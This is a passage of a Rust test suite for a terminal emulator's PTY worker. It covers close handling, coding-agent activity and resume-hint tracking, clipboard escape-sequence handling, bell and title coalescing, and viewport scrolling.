            .filter(|effect| matches!(effect, Effect::PtyWrite(_)))
            .count();
        let published = worker.published.clone();
        if !backpressured {
            // Release this test's reversible request so the child's actual
            // read and EOF also settle before any assertion can fail.
            worker.refuse_natural_close();
        }
        worker.run();
        let refusal = outcome.recv_timeout(Duration::from_secs(1));
        assert!(matches!(
            refusal,
            Ok(super::super::ipc::TerminalCloseResult::Unconfirmed { .. })
        ));
        assert!(
            prefix_preserved && !writer_failed,
            "a parser reply flushed older user input"
        );
        if backpressured {
            assert!(blocked && retained_replies > 0 && retained_replies <= 64);
            assert!(
                Instant::now() >= deadline,
                "reply backpressure must retain the original deadline"
            );
        }
        assert!(published.completed.load(Ordering::Acquire));
        assert!(events.try_iter().any(|event| matches!(
            event,
            TerminalEvent::Completed {
                exit_code: 7,
                signal: None,
                intentional: false
            }
        )));
    }
}

#[test]
fn deferred_close_does_not_certify_pty_failure_as_drain() {
    use super::super::ipc::TerminalCloseResult;

    for with_bytes in [false, true] {
        for read_error in [false, true] {
            let (mut worker, events) = capture_worker_for(LaunchRecipe {
                program: "/bin/sh".into(),
                arguments: vec!["-c".into(), "read line; exit 7".into()],
                working_directory: "/".into(),
                environment: Default::default(),
                unset_environment: Default::default(),
            });
            let (commands, receiver) = command_channel(1);
            worker.commands = receiver;
            let handle = TerminalHandle {
                inner: Arc::new(HandleInner {
                    commands,
                    events,
                    published: worker.published.clone(),
                    worker: joins::JoinOwner::empty(worker.published.clone()),
                }),
            };
            worker.writer.write_all(b"release\n").unwrap();
            let report = worker
                .child_exit_rx
                .recv_deadline(Instant::now() + Duration::from_secs(5))
                .unwrap();
            assert_eq!(report.as_ref().unwrap().as_ref().unwrap().exit_code(), 7);
            let (exit_relay, exits) = crossbeam_channel::bounded(1);
            exit_relay.send(report).unwrap();
            worker.child_exit_rx = exits;
            // Exercise both direct failure and Bytes coalescing into the
            // same failure. Neither a reader error nor disconnection is EOF.
            let (relay, messages) = crossbeam_channel::bounded(2);
            if with_bytes {
                relay
                    .send(PtyMessage::Bytes(b"FINAL_BEFORE_READ_FAILURE".to_vec()))
                    .unwrap();
            }
            if read_error {
                relay
                    .send(PtyMessage::Error("fixture read failure".into()))
                    .unwrap();
            }
            drop(relay);
            worker.pty_rx = messages;
            let (reply, outcome) = crossbeam_channel::bounded(1);
            handle
                .try_command(Command::CloseChecked {
                    allow_active: true,
                    deadline: Instant::now() + Duration::from_secs(5),
                    reply,
                })
                .unwrap();
            worker.run();
            let refusal = outcome.recv_timeout(Duration::from_secs(1));
            let completed = handle.is_completed();
            let events: Vec<_> = handle.events().try_iter().collect();
            let screen = handle.snapshot();
            let fence = handle.inner.published.input_order.lock().unwrap().handoff;
            drop(handle);
            assert!(matches!(refusal, Ok(TerminalCloseResult::Unknown(_))));
            assert!(!completed && !fence);
            assert!(
                !events
                    .iter()
                    .any(|event| matches!(event, TerminalEvent::Completed { .. }))
            );
            if with_bytes {
                assert!(screen.lines.iter().any(|line| {
                    line.cells
                        .iter()
                        .map(|cell| cell.text.as_str())
                        .collect::<String>()
                        .contains("FINAL_BEFORE_READ_FAILURE")
                }));
            }
        }
    }
}

#[test]
fn deferred_natural_close_keeps_registered_holder_receipt_authority() {
    if isolated_retirement_worker_case() {
        return;
    }
    event_notifier().unwrap();
    super::super::reactor::runtime().unwrap();
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let mut source = shell_session("read line; printf 'REGISTERED_FINAL_OUTPUT\\n'; exit 7");
    source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let recovery = crate::terminal::holder::Recovery {
        source: source.clone(),
        previous_sources: Vec::new(),
        relaunches: Vec::new(),
        options: crate::terminal::TerminalSpawnOptions::default(),
        execution_environment: None,
        execution_recipe: None,
        archived_history: None,
        launched_ceiling: None,
    };
    let (commands, inbox) = command_channel(1);
    let (events, event_receiver) = crossbeam_channel::unbounded();
    let published = Arc::new(PublishedState::new(true, Arc::new(|_| {})));
    let owner = joins::JoinOwner::new(published.clone(), joins::reserve().unwrap());
    let worker_owner = owner.clone();
    let worker_published = published.clone();
    let worker_source = source.clone();
    let (ready, initialized) = crossbeam_channel::bounded(1);
    let (release, start) = crossbeam_channel::bounded(1);
    let worker = thread::spawn(move || {
        // A genuine native join, holder release and durable receipt are
        // required here; the raw command fixture's empty owner is insufficient.
        let _body = joins::BodyCompletion(worker_owner);
        let mut worker = Worker::start(
            worker_source,
            TerminalConfig {
                holder_recovery: Some(recovery),
                ..TerminalConfig::default()
            },
            None,
            inbox,
            events,
            worker_published,
        )
        .unwrap()
        .0;
        worker.writer.write_all(b"release\n").unwrap();
        let report = worker
            .child_exit_rx
            .recv_deadline(Instant::now() + Duration::from_secs(5))
            .unwrap();
        assert_eq!(report.as_ref().unwrap().as_ref().unwrap().exit_code(), 7);
        assert!(!worker.child.unreaped());
        let (relay, exits) = crossbeam_channel::bounded(1);
        relay.send(report).unwrap();
        worker.child_exit_rx = exits;
        let _ = ready.send(());
        // Disconnect also releases the actual worker on assertion unwind.
        let _ = start.recv();
        worker.run();
    });
    owner.install(worker);
    let handle = TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events: event_receiver,
            published,
            worker: owner,
        }),
    };
    initialized
        .recv_timeout(crate::terminal::SPAWN_START_TIMEOUT + Duration::from_secs(5))
        .unwrap();
    let record = handle.holder_identity().unwrap().clone();
    assert!(record.holder.is_current() && !record.root.is_current());
    assert!(!handle.is_completed());
    let mut wrong_proof = proof.clone();
    wrong_proof.host_incarnation =
        crate::model::HostIncarnation::new(uuid::Uuid::new_v4().to_string());
    assert!(crate::terminal::holder::cleanup::authorize(&wrong_proof).is_err());
    let closed = thread::scope(|scope| {
        let close = scope.spawn(|| handle.close_with_receipt(&source, &proof));
        // Observe the real public request's priority admission before
        // allowing the worker to consume its queued genuine root report.
        let deadline = Instant::now() + Duration::from_secs(5);
        let admitted = loop {
            if handle
                .inner
                .published
                .priority_close
                .lock()
                .unwrap()
                .is_some()
            {
                break true;
            }
            if handle
                .inner
                .published
                .capture_rx
                .recv_deadline(deadline)
                .is_err()
            {
                break false;
            }
        };
        let _ = release.send(());
        let result = close.join().unwrap();
        assert!(
            admitted,
            "public checked close must precede the worker loop"
        );
        result
    });
    let completed = handle.is_completed();
    let joined = handle.worker_joined_for_test();
    let screen = handle.snapshot();
    let events: Vec<_> = handle.events().try_iter().collect();
    let confirmed = crate::terminal::holder::cleanup::confirmed(&source, &record, &proof);
    let mut wrong_source = source.clone();
    wrong_source
        .launch
        .arguments
        .push("different source".into());
    let wrong_source_confirmed =
        crate::terminal::holder::cleanup::confirmed(&wrong_source, &record, &proof);
    let mut wrong_record = record.clone();
    wrong_record.holder.start += 1;
    let wrong_holder_confirmed =
        crate::terminal::holder::cleanup::confirmed(&source, &wrong_record, &proof);
    drop(handle);
    assert!(closed.is_ok(), "{closed:?}");
    assert!(
        completed && joined,
        "public success requires actual worker teardown and join"
    );
    assert_eq!(confirmed, Ok(true));
    assert_eq!(wrong_source_confirmed, Ok(false));
    assert_eq!(wrong_holder_confirmed, Ok(false));
    assert!(screen.lines.iter().any(|line| {
        line.cells
            .iter()
            .map(|cell| cell.text.as_str())
            .collect::<String>()
            .contains("REGISTERED_FINAL_OUTPUT")
    }));
    assert_eq!(
        events
            .iter()
            .filter(|event| matches!(
                event,
                TerminalEvent::Completed {
                    exit_code: 7,
                    signal: None,
                    intentional: false,
                }
            ))
            .count(),
        1
    );
}

#[test]
fn fresh_omp_activity_does_not_require_a_resumable_session() {
    use crate::agent::{Activity, ActivityState, Provider};
    use std::time::Instant;
    let directory = tempdir().unwrap();
    let executable = directory.path().join("omp");
    agent_sleep_fixture(&executable);
    let (mut worker, events) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        program: executable.to_str().unwrap().into(),
        arguments: vec!["10".into()],
        working_directory: directory.path().into(),
        environment: BTreeMap::from([
            ("HOME".into(), directory.path().to_str().unwrap().into()),
            (
                "PI_CODING_AGENT_DIR".into(),
                directory.path().to_str().unwrap().into(),
            ),
        ]),
    });
    let deadline = Instant::now() + Duration::from_secs(3);
    while worker.observe_agent_process().is_none() {
        assert!(
            Instant::now() < deadline,
            "PTY foreground never became OMP; {}",
            foreground_evidence(&worker)
        );
        std::thread::sleep(Duration::from_millis(1));
    }
    // Only Linux verifies OMP's synthetic /dev/pts marker. Darwin should
    // still show fresh OMP activity while it cannot prove a resume identity.
    #[cfg(target_os = "linux")]
    {
        let pid = worker.agent_process.as_ref().unwrap().pid;
        let tty = std::fs::read_link(format!("/proc/{pid}/fd/0")).unwrap();
        let markers = directory.path().join("terminal-sessions");
        std::fs::create_dir(&markers).unwrap();
        std::fs::write(
            markers.join(format!(
                "pts-{}",
                tty.file_name().unwrap().to_str().unwrap()
            )),
            format!(
                "{}\n{}\n",
                directory.path().display(),
                directory
                    .path()
                    .join("sessions/fresh_12345678-1234-1234-1234-123456789abc.jsonl")
                    .display()
            ),
        )
        .unwrap();
    }
    worker.handle_command(Command::Hide);
    let generation = worker.generation;
    for title in ["π ⠋ fresh", "π ⠙ fresh", "π ! fresh", "π > fresh"] {
        worker.process_output(format!("\x1b]2;{title}\x07").into_bytes());
        assert!(
            worker
                .resume_hint
                .as_deref()
                .and_then(crate::model::agent_recovery::recipe_from_hint)
                .is_none(),
            "recognizing a fresh agent must not grant resume authority"
        );
    }
    let activity = events
        .try_iter()
        .filter_map(|event| match event {
            TerminalEvent::AgentActivityChanged(activity) => Some(activity),
            _ => None,
        })
        .collect::<Vec<_>>();
    assert_eq!(
        activity,
        [
            ActivityState::Unknown,
            ActivityState::Working,
            ActivityState::Waiting,
            ActivityState::Idle
        ]
        .map(|state| Some(Activity::new(Provider::Omp, state)))
    );
    assert_eq!(
        worker.generation, generation,
        "hidden activity must not render"
    );
    worker.run();
}

/// An ended terminal still names the conversation its agent ran, which
/// relaunching it, reading its transcript and continuing it in chat rely on:
/// neither an observation between the root's death and its reported exit nor
/// focusing the pane afterwards forgets it (#6983).
#[test]
fn an_exited_root_keeps_the_conversation_last_observed() {
    use std::time::Instant;
    let directory = tempdir().unwrap();
    let executable = directory.path().join("claude");
    agent_sleep_fixture(&executable);
    let (mut worker, events) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        program: executable.to_str().unwrap().into(),
        arguments: vec!["0.2".into()],
        working_directory: directory.path().into(),
        environment: BTreeMap::new(),
    });
    worker.resume_hint = Some("observed".into());
    let deadline = Instant::now() + Duration::from_secs(5);
    while worker.foreground_group().is_some() {
        assert!(Instant::now() < deadline, "the root never exited");
        std::thread::sleep(Duration::from_millis(1));
    }

    assert!(!worker.agent_exited);
    worker.refresh_resume_hint(true);
    assert_eq!(worker.resume_hint.as_deref(), Some("observed"));
    assert!(worker.agent_process.is_none());

    worker.agent_exited = true;
    worker.handle_command(Command::Focus(true));
    assert_eq!(worker.resume_hint.as_deref(), Some("observed"));
    assert!(
        !events
            .try_iter()
            .any(|event| matches!(event, TerminalEvent::ResumeHintChanged(_)))
    );
    worker.run();
}

/// An agent closing its conversation is seen in none for a moment, then only
/// by its command line, which names the one it was started in (#9435).
#[test]
fn a_look_that_finds_nothing_does_not_bring_back_the_first_conversation() {
    let conversation = |id: &str| LaunchRecipe {
        unset_environment: Default::default(),
        program: "agy".into(),
        arguments: vec!["--conversation".into(), id.into()],
        working_directory: "/".into(),
        environment: BTreeMap::new(),
    };
    let hint =
        |id| crate::model::agent_recovery::observed_hint_from_launch(&conversation(id)).unwrap();
    let (mut worker, _events) = capture_worker_for(LaunchRecipe {
        program: "/bin/sleep".into(),
        arguments: vec!["5".into()],
        ..conversation("")
    });
    let agent = crate::model::agent_recovery::AgentProcessIdentity { pid: 7, start: 5 };
    let (first, later) = (
        hint("45b36806-695e-4c11-a704-bccc3406e757"),
        hint("5f0f4c3e-0b0b-4b7e-9d1c-3a0f7d1f7a55"),
    );
    let source = |shown| {
        Some(crate::model::agent_recovery::HintSource {
            process: agent,
            shown,
        })
    };
    worker.adopt_resume_hint(Some(first.clone()), source(false), false);
    assert_eq!(worker.resume_hint.as_ref(), Some(&first));
    worker.adopt_resume_hint(Some(later.clone()), source(true), false);
    assert_eq!(worker.resume_hint.as_ref(), Some(&later));
    worker.adopt_resume_hint(None, None, false);
    assert_eq!(worker.resume_hint, None);
    worker.adopt_resume_hint(Some(first), source(false), false);
    assert_eq!(worker.resume_hint, Some(later));
}

/// A dying root can hold its terminal's foreground after its command line is
/// gone. This one is never recognized as an agent, and only whether it is
/// exiting changes.
#[test]
fn a_foreground_root_keeps_its_conversation_only_once_it_is_exiting() {
    let directory = tempdir().unwrap();
    let (mut worker, _events) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        program: "/bin/sleep".into(),
        arguments: vec!["5".into()],
        working_directory: directory.path().into(),
        environment: BTreeMap::new(),
    });
    assert!(worker.foreground_group().is_some());
    let start = worker.child_identity.as_ref().unwrap().process.start;

    worker.resume_hint = Some("observed".into());
    worker.child_identity.as_mut().unwrap().process.start = start + 1;
    worker.refresh_resume_hint(true);
    assert_eq!(worker.resume_hint.as_deref(), Some("observed"));

    worker.child_identity.as_mut().unwrap().process.start = start;
    worker.refresh_resume_hint(true);
    assert_eq!(worker.resume_hint, None);
}

#[test]
fn activity_application_rejects_replaced_processes_and_expired_results() {
    use crate::agent::{Activity, ActivityState, Provider};
    use std::time::Instant;
    let directory = tempdir().unwrap();
    let executable = directory.path().join("claude");
    // A harmless native executable with recognizable argv; no provider I/O.
    agent_sleep_fixture(&executable);
    let (mut worker, _) = capture_worker_for(LaunchRecipe {
        unset_environment: Default::default(),
        program: executable.to_str().unwrap().into(),
        arguments: vec!["10".into()],
        working_directory: directory.path().into(),
        environment: BTreeMap::new(),
    });
    let startup_deadline = Instant::now() + Duration::from_secs(3);
    let process = loop {
        if let Some(process) = worker.observe_agent_process().cloned() {
            break process;
        }
        assert!(
            Instant::now() < startup_deadline,
            "PTY foreground never became Claude; {}",
            foreground_evidence(&worker)
        );
        std::thread::sleep(Duration::from_millis(1));
    };
    let unknown = Some(Activity::new(Provider::Claude, ActivityState::Unknown));
    assert_eq!(
        *worker.published.agent_activity.lock().unwrap(),
        unknown,
        "a fresh foreground agent has identity before it reports activity"
    );
    let (reply, result) = crossbeam_channel::bounded(1);
    worker.handle_command(Command::ApplyAgentActivity {
        process: Box::new(process.clone()),
        activity: None,
        title: None,
        reply,
        deadline: Instant::now() + Duration::from_secs(3),
    });
    assert_eq!(
        result.recv().unwrap(),
        unknown,
        "unavailable provider state must not erase a confirmed live identity"
    );
    let working = Some(Activity::new(Provider::Claude, ActivityState::Working));
    let apply = |worker: &mut Worker, process: AgentProcess, deadline| {
        let (reply, result) = crossbeam_channel::bounded(1);
        worker.handle_command(Command::ApplyAgentActivity {
            process: Box::new(process),
            activity: working,
            title: None,
            reply,
            deadline,
        });
        result.recv().unwrap()
    };
    let deadline = || std::time::Instant::now() + Duration::from_secs(3);
    assert_eq!(apply(&mut worker, process.clone(), deadline()), working);
    let discovery_count =
        || crate::model::agent_recovery::FOREGROUND_AGENT_OBSERVATIONS.with(std::cell::Cell::get);
    let before = discovery_count();
    for _ in 0..100 {
        assert_eq!(apply(&mut worker, process.clone(), deadline()), working);
    }
    assert_eq!(
        discovery_count(),
        before,
        "unchanged samples must not descend /proc again"
    );
    let mut replaced = process.clone();
    replaced.start = replaced.start.wrapping_add(1);
    assert_eq!(apply(&mut worker, replaced, deadline()), None);
    assert_eq!(
        *worker
            .published
            .agent_activity
            .lock()
            .unwrap_or_else(|error| error.into_inner()),
        None
    );
    assert_eq!(apply(&mut worker, process.clone(), deadline()), working);
    let mut other_process = process.clone();
    other_process.pid += 1;
    assert_eq!(apply(&mut worker, other_process, deadline()), None);
    assert_eq!(apply(&mut worker, process.clone(), deadline()), working);
    assert_eq!(
        apply(&mut worker, process.clone(), std::time::Instant::now()),
        None
    );
    worker.adopt_agent_process(Some(process));
    worker.set_agent_activity(working);
    worker.adopt_agent_process(None);
    assert_eq!(
        *worker.published.agent_activity.lock().unwrap(),
        None,
        "a shell cannot retain the previous agent identity"
    );
    // The disconnected command channel drives normal kill/reap teardown.
    worker.run();
}

#[test]
fn parser_metadata_storm_is_collapsed_before_semantic_delivery() {
    let (mut worker, events) = capture_worker();
    let mut output = vec![b'\x07'; 1024 * 1024];
    for index in 0..10_000 {
        output.extend_from_slice(format!("\x1b]2;title-{index}\x07").as_bytes());
    }
    worker.process_output(output);
    assert_eq!(
        events.try_iter().collect::<Vec<_>>(),
        vec![
            TerminalEvent::Bell,
            TerminalEvent::TitleChanged("title-9999".into()),
        ]
    );
    worker.run();
}

#[test]
fn a_program_asking_for_a_notification_rings_the_bell() {
    for (output, rings) in [
        ("\x1b]9;Build finished\x07", true),
        ("\x1b]777;notify;Build;finished\x1b\\", true),
        // Progress, which is no request to look.
        ("\x1b]9;4;1;50\x07", false),
    ] {
        let (mut worker, events) = capture_worker();
        worker.process_output(output.as_bytes().to_vec());
        let rang = events.try_iter().any(|event| event == TerminalEvent::Bell);
        assert_eq!(rang, rings, "{output:?}");
        worker.run();
    }
}

#[test]
fn a_program_can_write_the_clipboards_but_never_read_or_clear_them() {
    use crate::terminal::ProgramClipboard::{Primary, Standard};
    let (mut worker, events) = capture_worker();
    let written = |events: &Receiver<TerminalEvent>| {
        events
            .try_iter()
            .filter_map(|event| match event {
                TerminalEvent::ClipboardWrite { clipboard, text } => Some((clipboard, text)),
                _ => None,
            })
            .collect::<Vec<_>>()
    };
    // "c29vbg==" is "soon", "eWFuaw==" is "yank".
    worker.process_output(
        b"\x1b]52;c;c29vbg==\x07\x1b]52;p;c29vbg==\x07\x1b]52;c;eWFuaw==\x1b\\".to_vec(),
    );
    worker.publish_program_copies();
    let mut copies = written(&events);
    worker.program_copies.next = None;
    worker.publish_program_copies();
    copies.extend(written(&events));
    copies.dedup();
    assert_eq!(copies.last(), Some(&(Standard, "yank".into())));
    assert!(copies.contains(&(Primary, "soon".into())));

    worker.program_copies.next = None;
    let replies = worker.effects.borrow().ordered.len();
    worker.process_output(
        b"\x1b]52;c;?\x07\x1b]52;c;\x07\x1b]52;c;!\x07\x1b]5522;type=read;dGV4dC9wbGFpbg==\x1b\\"
            .to_vec(),
    );
    worker.publish_program_copies();
    assert!(written(&events).is_empty());
    assert_eq!(worker.effects.borrow().ordered.len(), replies);
    assert!(
        !worker.reply_pending(),
        "a read must get no answer with contents"
    );
    worker.run();
}

#[test]
fn rapid_program_copies_leave_only_the_newest() {
    use crate::terminal::ProgramClipboard::{Primary, Standard};
    let now = std::time::Instant::now();
    let mut copies = ProgramCopies::default();
    copies.push(Standard, "first".into());
    assert_eq!(copies.take_ready(now), [(Standard, "first".to_owned())]);
    for index in 0..100 {
        copies.push(Standard, format!("copy {index}"));
        copies.push(Primary, "selected".into());
        assert!(
            copies
                .take_ready(now + PROGRAM_CLIPBOARD_INTERVAL / 2)
                .is_empty()
        );
    }
    assert!(copies.release_after().is_some());
    assert_eq!(
        copies.take_ready(now + PROGRAM_CLIPBOARD_INTERVAL),
        [
            (Standard, "copy 99".to_owned()),
            (Primary, "selected".to_owned())
        ]
    );
    assert!(copies.release_after().is_none());
}

#[test]
fn a_copy_takes_its_text_after_older_rows_are_dropped() {
    let (mut worker, events) = capture_worker();
    let write = |worker: &mut Worker, lines: std::ops::Range<usize>| {
        for start in lines.step_by(1_000) {
            let text = (start..start + 1_000)
                .fold(String::new(), |text, line| text + &format!("{line:07}\r\n"));
            worker.process_output(text.into_bytes());
        }
    };
    let latest = Arc::new(AtomicU64::new(1));
    let copy = |worker: &mut Worker, selection| {
        worker.handle_command(Command::CopySelection {
            request: uuid::Uuid::new_v4(),
            selection,
        });
        events
            .try_iter()
            .find_map(|event| match event {
                TerminalEvent::ClipboardText { result, .. } => Some(result),
                _ => None,
            })
            .unwrap()
    };
    // Fill the history until it drops rows, then name a row near its end.
    let mut line = 0;
    while worker.pruned_rows.measure(&worker.terminal).unwrap() == 0 {
        write(&mut worker, line..line + 1_000);
        line += 1_000;
        assert!(line < 5_000_000, "the history never reached its limit");
    }
    let wanted = format!("{:07}", line - 1);
    worker.handle_command(Command::Search {
        owner: None,
        request: 1,
        query: wanted.clone(),
        case_sensitive: true,
        latest,
    });
    let found = events
        .try_iter()
        .find_map(|event| match event {
            TerminalEvent::SearchResults { matches, .. } => matches.first().copied(),
            _ => None,
        })
        .unwrap();
    let before = worker.pruned_rows.last();
    while worker.pruned_rows.measure(&worker.terminal).unwrap() == before {
        write(&mut worker, line..line + 1_000);
        line += 1_000;
    }
    assert_eq!(copy(&mut worker, found), Ok(wanted));
    while worker.pruned_rows.measure(&worker.terminal).unwrap() <= found.start_row {
        write(&mut worker, line..line + 1_000);
        line += 1_000;
    }
    assert_eq!(copy(&mut worker, found), Err(search::unavailable()));
    worker.run();
}

#[test]
fn bells_publish_promptly_then_keep_one_pending_reminder() {
    let now = std::time::Instant::now();
    let mut bell = Bell {
        pending: true,
        ..Bell::default()
    };
    assert!(bell.take_ready(now));
    for _ in 0..10_000 {
        bell.pending = true;
        assert!(!bell.take_ready(now + BELL_INTERVAL / 2));
    }
    assert!(bell.take_ready(now + BELL_INTERVAL));
    assert!(!bell.pending);
    assert!(!bell.take_ready(now + 2 * BELL_INTERVAL));
}

#[test]
fn capture_credit_coalesces_batches_and_preserves_semantic_events() {
    let (mut worker, events) = capture_worker();
    worker.publish_snapshot(true);
    let first = worker.generation;
    worker.process_output(b"old".to_vec());
    worker.process_output(b"\r\x1b[2Klatest\x07\x1b]2;title\x07".to_vec());
    assert_eq!(worker.generation, first);
    assert_eq!(
        worker
            .published
            .activity
            .lock()
            .unwrap_or_else(|error| error.into_inner())
            .unwrap()
            .sequence,
        2
    );
    assert_eq!(
        events.try_iter().collect::<Vec<_>>(),
        vec![
            TerminalEvent::Bell,
            TerminalEvent::TitleChanged("title".into())
        ]
    );
    worker.published.acknowledge(first);
    worker.capture_if_ready();
    let snapshot = worker.published.snapshot.load_full();
    assert_eq!(
        snapshot.lines[0]
            .cells
            .iter()
            .take(6)
            .map(|cell| cell.text.as_str())
            .collect::<String>(),
        "latest"
    );
    assert_eq!(snapshot.activity.unwrap().sequence, 2);
    // Returning old credit cannot buy an extra snapshot.
    worker.process_output(b"!".to_vec());
    worker.published.acknowledge(first);
    worker.capture_if_ready();
    assert_eq!(worker.generation, first + 1);
    worker.published.acknowledge(first + 1);
    worker.capture_if_ready();
    assert_eq!(worker.published.snapshot.load().lines[0].cells[6].text, "!");
    // An ACK arriving before the next output also cannot strand that output.
    worker.published.acknowledge(worker.generation);
    worker.process_output(b"?".to_vec());
    assert_eq!(worker.published.snapshot.load().lines[0].cells[7].text, "?");
    worker.published.acknowledge(worker.generation);
    let previous = worker.published.snapshot.load_full();
    worker.process_output(b"\x1b[31m".to_vec());
    let activity_only = worker.published.snapshot.load_full();
    assert_eq!(activity_only.lines, previous.lines);
    assert!(activity_only.activity.unwrap().sequence > previous.activity.unwrap().sequence);
    worker.run();
}

fn published_row(worker: &Worker, row: usize) -> String {
    worker.published.snapshot.load().lines[row]
        .cells
        .iter()
        .map(|cell| cell.text.as_str())
        .collect::<String>()
        .trim_end()
        .to_owned()
}

/// Returns the consumer's credit for whatever is published, as a presented
/// frame would.
fn present(worker: &Worker) {
    worker.published.acknowledge(worker.generation);
}

#[test]
fn synchronized_update_publishes_only_its_finished_frame() {
    let (mut worker, _) = capture_worker();
    worker.process_output(b"old frame".to_vec());
    worker.publish_snapshot(true);
    present(&worker);
    let before = worker.generation;

    // A TUI repainting after SIGWINCH clears the screen inside the update.
    // Reads split the repaint anywhere, so the clear can arrive alone.
    worker.process_output(b"\x1b[?2026h\x1b[H\x1b[2J".to_vec());
    assert_eq!(
        worker.generation, before,
        "the cleared screen was published"
    );
    assert_eq!(published_row(&worker, 0), "old frame");
    assert!(worker.synchronized_release_after().is_some());
    worker.process_output(b"new ".to_vec());
    // Credit returning mid-update cannot publish the half-drawn frame either.
    worker.capture_if_ready();
    assert_eq!(worker.generation, before);

    worker.process_output(b"frame\x1b[?2026l".to_vec());
    assert_eq!(worker.generation, before + 1);
    assert_eq!(published_row(&worker, 0), "new frame");
    assert_eq!(worker.synchronized_release_after(), None);
    worker.run();
}

fn read_worker_viewport(
    worker: &mut Worker,
    offset: Option<u64>,
    rows: u16,
    share_rows: bool,
) -> Arc<RenderSnapshot> {
    read_worker_viewport_at(worker, ViewportPosition::Absolute(offset), rows, share_rows)
}

fn read_worker_viewport_at(
    worker: &mut Worker,
    position: ViewportPosition,
    rows: u16,
    share_rows: bool,
) -> Arc<RenderSnapshot> {
    let (reply, result) = crossbeam_channel::bounded(1);
    assert!(!worker.handle_command(Command::ReadViewport {
        position,
        rows: Some(rows),
        share_rows,
        reply
    }));
    result
        .recv_timeout(Duration::from_secs(3))
        .unwrap()
        .unwrap()
}

fn read_anchored_viewport(
    worker: &mut Worker,
    anchor: &Arc<ViewportAnchor>,
    rows: u16,
) -> Arc<RenderSnapshot> {
    read_worker_viewport_at(
        worker,
        ViewportPosition::Anchored(anchor.clone()),
        rows,
        false,
    )
}

fn pin_viewport_near_bottom(
    worker: &mut Worker,
    rows: u16,
) -> (Arc<ViewportAnchor>, crate::terminal::ScrollSnapshot) {
    worker.process_output(
        (0..65)
            .map(|row| format!("output row {row}\r\n"))
            .collect::<String>()
            .into_bytes(),
    );
    let bottom = read_worker_viewport(worker, None, rows, false);
    let maximum = bottom.scroll.max_offset();
    let offset = maximum.checked_sub(2).unwrap();
    let anchor = Arc::new(ViewportAnchor::at(offset, maximum).unwrap());
    let scrolled = read_anchored_viewport(worker, &anchor, rows);
    assert_eq!(scrolled.scroll.offset, offset);
    (anchor, scrolled.scroll)
}

#[test]
fn pinned_viewport_follows_output_after_resize_to_bottom() {
    let (mut worker, _) = capture_worker();
    let mut size = worker.current_size;
    let (anchor, pinned) = pin_viewport_near_bottom(&mut worker, size.rows);
    let pending = Arc::new(anchor.scroll_by(-1, pinned.max_offset()).unwrap());
    size.rows += 4;
    present(&worker);
    worker.resize(size);
    let resized = read_anchored_viewport(&mut worker, &anchor, size.rows);
    assert_eq!(resized.scroll.offset, resized.scroll.max_offset());

    worker.process_output(b"new row\r\n".repeat(8));
    let followed = read_anchored_viewport(&mut worker, &anchor, size.rows);
    assert!(followed.scroll.max_offset() > resized.scroll.max_offset());
    assert_eq!(followed.scroll.offset, followed.scroll.max_offset());
    assert!(anchor.follows());

    // A scroll request already based on the pin still uses that row after
    // the original view starts following.
    let moved = read_anchored_viewport(&mut worker, &pending, size.rows);
    assert_eq!(moved.scroll.offset, pinned.offset - 1);
    worker.run();
}

#[test]
fn pinned_viewport_follows_output_after_scrollback_clear() {
    let (mut worker, _) = capture_worker();
    let rows = worker.current_size.rows;
    let (anchor, _) = pin_viewport_near_bottom(&mut worker, rows);
    worker.process_output(b"\x1b[3J".to_vec());
    let cleared = read_anchored_viewport(&mut worker, &anchor, rows);
    assert_eq!(cleared.scroll.max_offset(), 0);
    assert_eq!(cleared.scroll.offset, 0);

    worker.process_output(b"new row\r\n".repeat(8));
    let followed = read_anchored_viewport(&mut worker, &anchor, rows);
    assert!(followed.scroll.max_offset() > 0);
    assert_eq!(followed.scroll.offset, followed.scroll.max_offset());
    assert!(anchor.follows());
    worker.run();
}

#[test]
fn frozen_viewport_keeps_the_row_of_an_unresolved_absolute_anchor() {
    use super::super::ipc::TerminalScroll;

    let (mut worker, events) = capture_worker();
    let rows = 1;
    let (pinned, scroll) = pin_viewport_near_bottom(&mut worker, rows);
    let pending = Arc::new(ViewportAnchor::at(scroll.offset, scroll.max_offset()).unwrap());
    let live = read_anchored_viewport(&mut worker, &pinned, rows);

    let handle = finish_worker_with_archive_budget(worker, &events, 4096);
    let omitted = live.scroll.total - handle.snapshot().scroll.total;
    assert!(omitted > 0 && omitted < live.scroll.offset);
    for anchor in [Arc::clone(&pending), pinned] {
        let frozen = handle
            .viewport_snapshot_admitted(Some(anchor), Some(rows), true, false, || ())
            .unwrap();
        assert_eq!(frozen.scroll.offset, live.scroll.offset - omitted);
        assert_eq!(frozen.lines[0].cells, live.lines[0].cells);
    }

    let read_after_scroll = |previous, scroll| {
        let (anchor, _) = handle.scroll_viewport_anchor(previous, scroll, Some(rows));
        handle
            .viewport_snapshot_admitted(anchor.map(Arc::new), Some(rows), true, false, || ())
            .unwrap()
            .scroll
            .offset
    };
    assert_eq!(read_after_scroll(None, TerminalScroll::Row(1)), 1);
    assert_eq!(
        read_after_scroll(Some(&pending), TerminalScroll::Lines(-1)),
        live.scroll.offset - omitted - 1
    );
}

#[test]
fn a_view_goes_from_prompt_to_prompt() {
    use super::super::ipc::TerminalScroll::{self, Lines, Prompts};
    use ghostty_vt::terminal::ScrollViewport;

    let (mut worker, _) = capture_worker();
    let rows = worker.current_size.rows;
    let mut output = String::new();
    for command in 0..3 {
        output += &format!("\x1b]133;A\x07$ \x1b]133;B\x07run {command}\r\n\x1b]133;C\x07");
        output += &format!("output of {command}\r\n").repeat(usize::from(rows) * 2);
        output += "\x1b]133;D;0\x07";
    }
    worker.process_output(output.into_bytes());
    let block = u64::from(rows) * 2 + 1;
    let bottom = read_worker_viewport(&mut worker, None, rows, false);
    let maximum = bottom.scroll.max_offset();

    let mut view = None;
    let mut go = |worker: &mut _, moves: &[TerminalScroll]| {
        for scroll in moves {
            view =
                ViewportAnchor::for_scroll(view.as_deref(), *scroll, maximum, None).map(Arc::new);
        }
        let anchor = view.as_ref().unwrap();
